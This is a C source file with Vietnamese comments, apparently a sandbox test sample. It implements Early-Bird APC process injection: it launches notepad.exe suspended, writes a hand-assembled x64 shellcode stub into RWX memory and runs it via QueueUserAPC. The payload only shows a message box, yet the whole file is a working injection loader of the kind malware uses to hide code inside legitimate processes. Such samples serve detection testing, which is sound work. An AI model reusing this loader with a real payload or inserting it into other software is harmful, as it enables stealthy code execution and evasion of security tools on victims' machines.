/*
 * g1_03_classic_msgbox.c  [PAYLOAD-CLASSIC TEST — third-party sandbox]
 *
 * Loader: hình hài Early-Bird APC (giống g1_03): CreateProcess notepad
 * SUSPENDED -> VirtualAllocEx + WriteProcessMemory -> QueueUserAPC ->
 * ResumeThread. Payload: stub x64 gọi MessageBoxA trong notepad.
 *
 * KHÔNG dùng cho benchmark — chỉ upload test.
 */
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#define OFFSET_STUB     0x000
#define OFFSET_PARAMS   0x100
#define OFFSET_TEXT     0x200
#define OFFSET_CAPTION  0x300

typedef struct _MSGBOX_PARAMS {
    UINT_PTR pfnMessageBoxA;
    UINT_PTR pText;
    UINT_PTR pCaption;
} MSGBOX_PARAMS;

static const unsigned char g_StubMsgBoxX64[] = {
    0x53,
    0x48, 0x83, 0xEC, 0x28,
    0x48, 0x89, 0xCB,
    0x31, 0xC9,
    0x48, 0x8B, 0x53, 0x08,
    0x4C, 0x8B, 0x43, 0x10,
    0x45, 0x31, 0xC9,
    0xFF, 0x13,
    0x31, 0xC0,
    0x48, 0x83, 0xC4, 0x28,
    0x5B,
    0xC3
};

int main(void) {
    HMODULE hUser32 = LoadLibraryA("user32.dll");
    if (!hUser32) return EXIT_FAILURE;
    UINT_PTR pfnMessageBoxA = (UINT_PTR)GetProcAddress(hUser32, "MessageBoxA");
    if (!pfnMessageBoxA) return EXIT_FAILURE;

    /* 1. Suspended victim */
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));
    char targetCmd[] = "notepad.exe";
    if (!CreateProcessA(NULL, targetCmd, NULL, NULL, FALSE,
                        CREATE_SUSPENDED, NULL, NULL, &si, &pi))
        return EXIT_FAILURE;

    /* 2. Inject stub into suspended child */
    LPVOID pRemoteBase = VirtualAllocEx(pi.hProcess, NULL, 4096,
                                        MEM_COMMIT | MEM_RESERVE,
                                        PAGE_EXECUTE_READWRITE);
    if (!pRemoteBase) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }

    MSGBOX_PARAMS params;
    params.pfnMessageBoxA = pfnMessageBoxA;
    params.pText    = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_TEXT);
    params.pCaption = (UINT_PTR)((BYTE *)pRemoteBase + OFFSET_CAPTION);

    SIZE_T written = 0;
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_STUB,
                       g_StubMsgBoxX64, sizeof(g_StubMsgBoxX64), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_PARAMS,
                       &params, sizeof(params), &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_TEXT,
                       "early-bird apc msgbox", 22, &written);
    WriteProcessMemory(pi.hProcess, (BYTE *)pRemoteBase + OFFSET_CAPTION,
                       "G1_03_CLASSIC", 14, &written);

    /* 3. Queue APC vào main thread suspended -> chạy ngay khi resume */
    if (!QueueUserAPC((PAPCFUNC)((BYTE *)pRemoteBase + OFFSET_STUB),
                      pi.hThread, (ULONG_PTR)((BYTE *)pRemoteBase + OFFSET_PARAMS))) {
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return EXIT_FAILURE;
    }
    ResumeThread(pi.hThread);

    /* 4. Dialog blocks — parent dọn sau 8s */
    WaitForSingleObject(pi.hProcess, 8000);
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    return 0;
}
